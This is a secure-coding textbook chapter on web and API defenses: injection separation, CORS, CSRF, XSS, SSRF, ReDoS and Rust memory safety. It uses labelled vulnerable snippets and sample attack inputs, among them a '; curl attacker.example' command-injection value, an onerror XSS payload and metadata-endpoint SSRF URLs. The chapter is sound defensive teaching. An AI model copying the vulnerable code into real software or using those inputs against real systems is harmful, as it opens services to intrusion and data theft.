---
title: Chapter 5. Web, API, and Modern Secure Coding Practices
description: Eradicating injections by separating data from instructions (SQLi, dynamic identifiers, OS commands, SSTI), browser and HTTP defenses (SOP, CORS, CSRF, XSS, Trusted Types, Strict-CSP, SRI), API robustness (mass assignment, SSRF, DNS rebinding, ReDoS, rate limits, idempotency), turning Rust types and memory safety into deterministic verifiers (plus TypeScript/Go equivalents), and the six common AI coding anti-patterns.
lang: en
author: Sorane Security Architecture Working Group
date: "2027-01-01"
status: published
---

# Chapter 5. Web, API, and Modern Secure Coding Practices

:::lead
With trust boundaries, data lifecycle, tokens, and cloud isolation locked down in Part I, it is time to seal vulnerability classes inside actual code. Telling humans—or AI agents—to "be careful" is the weakest possible defense. This chapter spans web, HTTP, API security, and memory-safe Rust engineering so **dangerous code fails loudly at compile time or in automated tests.**
:::

## 5.1 Incident Scenario: How "Good Enough to Ship" Broke in One Day

A team built a customer portal that listed submitted XML/JSON applications and posted status notifications to customer-configured Webhook URLs. Every feature passed functional QA and looked readable enough in review.

Under deadline pressure, six ordinary shortcuts slipped in:
- Users asked to sort the application table by column; because SQL placeholders cannot bind identifiers, `${sortBy}` went straight into a template string.
- Local frontend dev hit a [CORS]{.index term="CORS" sort="cors"} error, so the API reflected the incoming `Origin` header alongside `Access-Control-Allow-Credentials: true`.
- To render bold titles and line breaks cleanly, one React component used `dangerouslySetInnerHTML`.
- Webhook URL checks settled for `url.startsWith("https://")`.
- Email validation pasted in an AI-suggested regular expression verbatim.
- Because the XML count field came from an internal feed, the Rust worker called `.unwrap()`.

Within 24 hours of launch, all six exploded simultaneously: `sortBy` leaked the database ([[term:sqli]]); a malicious page read authenticated JSON responses from an admin's browser via reflected CORS; a crafted title triggered [[term:xss]]; a Webhook redirect hit the cloud metadata API ([[term:ssrf]]); a malicious email string pinned CPU via [[term:redos]]; and one deeply nested XML panicked the Rust worker. None were exotic zero-days—**every single one would have been caught automatically before merge by strong types, safe wrappers, and a handful of negative tests.**

## 5.2 The Root of Every Injection: Separating Data From Instructions

Newcomers often feel overwhelmed by injection names—[[term:sqli]], OS command injection, LDAP injection, SSTI, header injection, and even [[term:prompt-injection]] (Chapter 9). Stop memorizing them separately. **They are all one bug: concatenating untrusted *data* directly into a downstream interpreter's *instructions*.** Quotes, semicolons, or `<script>` tags stop being passive strings and start steering the SQL engine, shell, HTML parser, template engine, or LLM.

### SQL Injection and the Dynamic-Identifier Trap

Most engineers already know not to write `WHERE email = '${email}'`. Yet [[term:sqli]] persists because **placeholders (`?`, `$1`) bind values—not identifiers** such as `ORDER BY` column names, sort directions (`ASC`/`DESC`), or table names.

```ts title="bad/list-docs.ts"
// BAD: interpolates untrusted identifiers directly into SQL syntax
export async function listDocs(db: D1Database, tenantId: string, sortBy: string, dir: string) {
  const sql = `
    SELECT id, title, updated_at
      FROM docs
     WHERE tenant_id = ?
     ORDER BY ${sortBy} ${dir}
     LIMIT 50
  `;
  return db.prepare(sql).bind(tenantId).all();
}
```

Never try to strip "bad characters." Instead, **map untrusted input through an explicit allowlist (`Map`) and interpolate only hardcoded constants:**

```ts title="good/list-docs.ts"
// GOOD: input only performs a Map lookup; only constant literals reach SQL
const SORT_COLUMNS = new Map<string, string>([
  ["title", "title"],
  ["updated_at", "updated_at"],
  ["created_at", "created_at"],
]);

const SORT_DIRS = new Map<string, string>([
  ["asc", "ASC"],
  ["desc", "DESC"],
]);

export async function listDocs(
  db: D1Database,
  tenantId: string,
  sortBy: string,
  dir: string,
) {
  const column = SORT_COLUMNS.get(sortBy);
  const direction = SORT_DIRS.get(dir.toLowerCase());
  if (!column || !direction) {
    throw new BadRequestError("invalid sort parameter");
  }
  const sql = `
    SELECT id, title, updated_at
      FROM docs
     WHERE tenant_id = ?
     ORDER BY ${column} ${direction}
     LIMIT 50
  `;
  return db.prepare(sql).bind(tenantId).all();
}
```

### OS Commands and Templates

Apply the same boundary when shelling out for PDF rendering or image resizing. ``exec(`convert ${filename} out.png`)`` invokes `/bin/sh -c`, turning `; curl attacker.example` into remote code execution. Always call argument-array APIs (`execFile` or Rust's `Command::new("convert").arg(path)`), place `--` before user paths so leading hyphens cannot become flags, and normalize paths. Likewise, never compile user input as a template source string (SSTI)—pass data strictly into fixed templates.

## 5.3 Browser and HTTP Defenses: Origin, SOP, CORS, CSRF, XSS, and Strict-CSP

:::{note} How the Attack Works: XSS, CSRF, CORS, and SOP on One Map
The **Same-Origin Policy (SOP)** is the browser's baseline wall preventing one origin from reading another origin's responses. **CORS** is a server header relaxing that wall selectively. **CSRF** abuses automatically attached cookies to submit state-changing requests from another site—it works even without reading the response. **XSS** injects attacker JavaScript *inside* the genuine origin, bypassing [SOP]{.index term="SOP (Same-Origin Policy)" sort="sop"} completely to drive actions as the victim.
:::

### Same-Origin Policy (SOP) and Two Fatal CORS Myths

An origin is the tuple `(scheme, host, port)`. **[[term:sop]]** stops a sketchy news site from reading your banking tab. When a separate SPA (`app.example.com`) calls an API (`api.example.com`), **[[term:cors]]** selectively relaxes read restrictions.

Two myths wreck real deployments:
1. **"CORS protects my API."** It does not. CORS governs *browser reads only*; `curl` and attacker servers ignore CORS entirely.
2. **Reflecting the `Origin` header with `Access-Control-Allow-Credentials: true`.** That destroys SOP completely, letting *any* website send credentialed requests and read the JSON responses.

Prefer serving your SPA behind a same-origin [BFF]{.index term="BFF (Backend for Frontend)" sort="bff"} (Chapter 3) so CORS disappears. When cross-origin reads are unavoidable, match `Origin` against an exact allowlist (`ALLOWED_ORIGINS.has(origin)`), omit headers on mismatch, and never allow `null` or substring checks (`evil-example.com` passes `includes("example.com")`).

### CSRF: Three-Layer Defense for Cookie Sessions

Because browsers attach cookies automatically, cookie-authenticated APIs must layer three **[[term:csrf]]** defenses: (1) `SameSite=Lax` (or `Strict` on admin consoles), (2) verify browser-enforced **`Sec-Fetch-Site` (`same-origin`) and `Origin` headers** on all state-changing methods (`POST`/`PUT`/`PATCH`/`DELETE`), and (3) add per-session CSRF tokens in custom headers where appropriate. Never mutate state on `GET`.

### Eliminating XSS Structurally: Safe DOM Sinks, Trusted Types, Strict-CSP, and SRI

```ts title="bad/ui.ts"
// BAD: <img src=x onerror=...> executes JavaScript immediately
export function renderTitle(container: HTMLElement, title: string): void {
  container.innerHTML = `<p>${title}</p>`;
}
```

Ban raw HTML sinks (`innerHTML`, `outerHTML`, `document.write`, `dangerouslySetInnerHTML`, `eval`, `new Function`) via linter rules and default to `textContent` / `replaceChildren()`:

```ts title="good/ui.ts"
// GOOD: textContent always renders pure text
export function renderTitle(container: HTMLElement, title: string): void {
  const paragraph = document.createElement("p");
  paragraph.textContent = title;
  container.replaceChildren(paragraph);
}
```

When rich HTML (such as rendered Markdown) is truly required, centralize a strict allowlist sanitizer (e.g., DOMPurify) behind one helper and reinforce it at the browser layer:
1. **[[term:strict-csp]]**: strip `unsafe-inline` and `unsafe-eval`, allowing scripts only via cryptographic `nonce` or hash.
2. **[[term:trusted-types]]**: enforce `require-trusted-types-for 'script'` so raw string assignments to DOM sinks throw runtime type errors.
3. **SHA-384 [[term:sri]]**: pin cryptographic hashes on JS/CSS assets to reject CDN tampering.

:::{note} Operational Reality: Phasing Strict-CSP Into Legacy Apps
When third-party payment widgets, analytics tags, or chat scripts make day-one strict CSP risky: (1) deploy **`Content-Security-Policy-Report-Only`** first to map violations; (2) enforce strict policies on **auth, billing, and admin pages first**; and (3) isolate essential third-party widgets inside **`sandbox`-restricted cross-origin `iframe`s** (while banning dangerous DOM sinks via ESLint everywhere from day one).
:::

## 5.4 API Robustness: Path Confinement, Mass Assignment, SSRF, ReDoS, Rate Limits, and Idempotency

### Path Confinement

Stripping `../` with `replace` fails against `....//`, URL encoding, and null bytes. Resolve to absolute paths and check the trailing separator:

```ts title="good/path-guard.ts"
import { resolve, sep } from "node:path";

/** Structurally prevents path traversal outside baseDir */
export function confinePath(baseDir: string, userRelativePath: string): string {
  if (userRelativePath.includes("\0")) {
    throw new BadRequestError("null byte is forbidden");
  }
  const base = resolve(baseDir);
  const target = resolve(base, userRelativePath);
  if (target !== base && !target.startsWith(`${base}${sep}`)) {
    throw new ForbiddenError("path escapes base directory");
  }
  return target;
}
```

Checking `${base}${sep}` prevents `/var/data-secret/keys.txt` from matching `/var/data`. When symlinks may exist, resolve `realpath` before checking.

### Mass Assignment

Passing raw `req.body` into an ORM update (`data: req.body`) enables **[[term:mass-assignment]]**: attackers tack `"role": "admin"` or `"tenantId": "victim"` onto an ordinary profile edit. Parse *every* input through a strict allowlist DTO schema (e.g., Zod, Serde `deny_unknown_fields`) omitting internal fields entirely.

### SSRF and DNS Rebinding

Checking `rawUrl.startsWith("https://")` ignores `https://user:pass@169.254.169.254/`, IPv6-mapped IPv4 (`http://[::ffff:127.0.0.1]/`), and open redirects.

```ts title="good/url-guard.ts"
/** Allowlist guard for fixed external HTTPS integrations */
export function assertAllowedHttpsUrl(rawUrl: string, allowedHosts: ReadonlySet<string>): URL {
  const parsed = new URL(rawUrl);
  if (parsed.protocol !== "https:") {
    throw new BadRequestError("only https is allowed");
  }
  if (parsed.username !== "" || parsed.password !== "") {
    throw new BadRequestError("userinfo in URL is forbidden");
  }
  if (!allowedHosts.has(parsed.hostname)) {
    throw new ForbiddenError("host is not allowlisted");
  }
  return parsed;
}
```

When connecting to arbitrary customer Webhook hosts, also defeat **[[term:dns-rebinding]]**: reject loopback, private IPv4/IPv6, link-local (`169.254.0.0/16`), and IPv6-mapped addresses; **pin the outbound connection directly to the validated IP** (preserving `Host` and TLS SNI); and disable redirects (or re-validate every hop).

### ReDoS

AI loves generating nested quantifiers like `(a+)+$` or `^([a-zA-Z0-9._-]+)+@`. On backtracking engines (e.g., standard JS `RegExp`), a short mismatching suffix triggers exponential `O(2^n)` CPU lockups (**[[term:redos]]**). Cap input length first, prefer linear-time `O(n)` engines (Rust `regex`, RE2), and scan JS regexes statically in CI.

:::{note} How the Attack Works: SSRF, DNS Rebinding, and ReDoS
**SSRF** tricks a server into calling internal networks or metadata endpoints (`169.254.169.254`). **DNS rebinding** evades naive validation by returning a public IP during inspection and swapping to an internal IP milliseconds later via a short TTL. **ReDoS** exploits catastrophic regex backtracking so a few dozen bytes pin CPU at 100%.
:::

### Rate Limits, Idempotency, and Safe Errors

Enforce rate limits per IP, user, and tenant—with tight budgets on expensive routes (PDF conversion, LLM calls). Protect state-changing endpoints (payments, approvals, job submission) against double execution using **`Idempotency-Key` ([[term:idempotency]])**. Never leak stack traces, SQL errors, internal hostnames, or library versions in HTTP responses—return an opaque correlation ID and brief error code while logging details securely.

## 5.5 Type Systems and Memory Safety as Verifiers (Rust Core & Equivalents)

Parse untrusted inputs (XML, PDF, ZIP, JSON) and verify signatures inside memory-safe languages such as Rust, where the **compiler itself acts as a deterministic verifier**:

```rust title="bad/parse.rs"
// BAD: panics on malformed input and compares secrets with non-constant-time `==`
pub fn verify_and_parse(expected_token: &[u8], provided: &[u8], input: &str) -> usize {
    assert!(expected_token == provided);
    let count: usize = input.trim().parse().unwrap();
    count
}
```

```rust title="good/parse.rs"
#![forbid(unsafe_code)]
#![cfg_attr(not(test), deny(clippy::unwrap_used, clippy::expect_used, clippy::panic))]

use subtle::ConstantTimeEq;
use zeroize::Zeroizing;

pub const MAX_INPUT_BYTES: usize = 16 * 1024 * 1024;
pub const MAX_NESTING_DEPTH: usize = 128;

/// Constant-time secret check with memory wiped on drop
pub fn verify_token(expected: &[u8], provided: &[u8]) -> bool {
    let secret = Zeroizing::new(expected.to_vec());
    if secret.len() != provided.len() {
        return false;
    }
    secret.as_slice().ct_eq(provided).into()
}

/// Sans-IO clock check: caller injects `now`
pub fn check_validity(not_before: u64, expires_at: u64, now: u64) -> Result<(), ParseError> {
    if now < not_before {
        return Err(ParseError::NotYetValid);
    }
    if now >= expires_at {
        return Err(ParseError::Expired);
    }
    Ok(())
}

/// Enforces size, UTF-8, overflow, and depth bounds via Result
pub fn parse_bounded_count(input: &[u8], current_depth: usize) -> Result<usize, ParseError> {
    if input.len() > MAX_INPUT_BYTES {
        return Err(ParseError::InputTooLarge);
    }
    let _next = current_depth
        .checked_add(1)
        .filter(|&d| d <= MAX_NESTING_DEPTH)
        .ok_or(ParseError::NestingTooDeep)?;
    let s = core::str::from_utf8(input).map_err(|_| ParseError::InvalidUtf8)?;
    s.trim().parse::<usize>().map_err(|_| ParseError::InvalidNumber)
}
```

`#![forbid(unsafe_code)]` and `deny(clippy::unwrap_used, clippy::expect_used, clippy::panic)` stop any future `.unwrap()` at compile time. Keeping clocks and I/O outside (**[[term:sans-io]]**) makes cores trivially testable and Wasm-ready. Always enforce **five hard parser bounds** (input bytes, nesting depth, expanded size against zip bombs, element count, and step count), and route untrusted uploaded files (PDF, Office, images, archives) through **[[term:cdr]]** before handing them downstream.

### Porting the Same Invariants to TypeScript and Go

| Rust Invariant | TypeScript / Node.js Equivalent | Go Equivalent |
| --- | --- | --- |
| Ban `unsafe` & `unwrap()` | `strict: true`, `noUncheckedIndexedAccess`, `@typescript-eslint/no-non-null-assertion`, Zod at boundaries | Avoid `panic` (always return `error`), enforce `gosec` / `staticcheck` |
| Typed `VerifiedActor` | Branded types (`__brand: "VerifiedActor"`) blocking raw strings | Unexported-field struct minted solely inside the auth package |
| Constant-time compare | `crypto.timingSafeEqual` (after length check) | `crypto/subtle.ConstantTimeCompare` |
| [[term:sans-io]] clock | `clock: () => number` / DI interface | `now func() time.Time` / `Clock` interface |
| Linear-time regex | Length cap + `re2` / static ReDoS check | Standard `regexp` package (RE2-backed) |

## 5.6 Six Common AI Coding Anti-Patterns Mapped to Verifiers

```d2 alt="Secure implementation pipeline flowing from untrusted input bounds and DTO schemas, through injection separation and SSRF guards, into memory-safe Sans-IO core execution, and out through textContent Strict-CSP SRI and safe error responses" caption="Figure 5.1 Multi-layer secure coding pipeline from input to browser output"
direction: down

in: "1. Untrusted Input Boundary\nSize / depth / element caps\nStrict DTO schemas (no mass assignment)"
sep: "2. Separation & Outbound Guards\nPlaceholders + identifier allowlists\nNo shell / SSRF & DNS-rebinding checks"
core: "3. Core Logic (Type & Memory Safety)\nforbid(unsafe) / no panics / Sans-IO\nLinear regex / constant-time compare"
out: "4. Output & Browser Boundary\ntextContent / Trusted Types / Strict-CSP\nSHA-384 SRI / CORS allowlist / safe errors" { shape: cylinder }

in -> sep -> core -> out
```

| # | Frequent AI Anti-Pattern | Why AI Emits It | Deterministic Verifier |
| --- | --- | --- | --- |
| 1 | `ORDER BY ${col}`, `exec()`, `innerHTML` | Common in short tutorial snippets | ESLint/Semgrep bans, SQL-identifier negative tests, [[term:strict-csp]] |
| 2 | Reflected `Origin` CORS + `credentials: true` | Quick fix for local dev errors | Integration test verifying unknown origins omit CORS headers |
| 3 | Passing `req.body` straight into ORM ([[term:mass-assignment]]) | Less boilerplate | Negative test injecting `role: "admin"` and confirming rejection/ignore |
| 4 | `startsWith("https://")` URL checks / `../` replace | Happy-path URLs look simple | Unit tests for internal IPs, IPv6-mapped IPv4, redirects, traversal |
| 5 | Backtracking regex, unbounded parser, `unwrap()` | Small happy-path fixtures | Oversize/deep-nesting/ReDoS tests, [[term:fuzzing]], Clippy lint bans |
| 6 | Plain `==` on secrets / leaking stack traces | Easier debugging | Constant-time lint/convention, tests asserting redacted error payloads |

## 5.7 Design Review & Vendor Acceptance Checklist

- [ ] Are data and instructions separated across SQL values, dynamic identifiers (`ORDER BY`), OS commands, and templates?
- [ ] Is [[term:cors]] allowlisted (never reflected), with layered [[term:csrf]] protection (`SameSite` + `Sec-Fetch-Site`/`Origin` + token) and [[term:strict-csp]], [[term:trusted-types]], and SHA-384 [[term:sri]] deployed (or phased via `Report-Only` + `sandbox` iframes on legacy pages)?
- [ ] Are API inputs parsed via strict DTO schemas (blocking [[term:mass-assignment]]), with path confinement, [[term:ssrf]] / [[term:dns-rebinding]] defenses, linear regex, rate limits, [[term:idempotency]], and safe errors?
- [ ] Do untrusted parsers enforce memory safety, panic bans, [[term:sans-io]], constant-time comparison, **five hard bounds** (plus **[[term:cdr]]** for uploaded documents/files), and equivalent linter/type invariants in non-Rust stacks?

:::{tip} Coding & Review Exercise 5.1: Design Seven Negative Tests
Given (a) a function reading uploaded JSON config and POSTing to `webhook_url`, and (b) an API listing applications sorted by `sortBy`, specify **seven negative tests** covering: oversize input, deep nesting, disallowed scheme, internal/IPv6-mapped IP, redirect abuse, dynamic `ORDER BY` injection, and injected `role: "admin"` field—listing expected status code and failure reason for each.
:::

## 5.8 References & Primary Standards

- OWASP ASVS (Application Security Verification Standard) & OWASP API Security Top 10 (2023)
- W3C Content Security Policy Level 3, [Trusted Types]{.index term="Trusted Types" sort="trusted types"}, and Subresource Integrity ([SRI]{.index term="SRI (Subresource Integrity)" sort="sri"})
- MDN Web Docs: Same-Origin Policy, CORS, HTTP Cookies, and CSRF
- The Rust Reference & Clippy Lints (`forbid(unsafe_code)`, `unwrap_used`, `expect_used`)
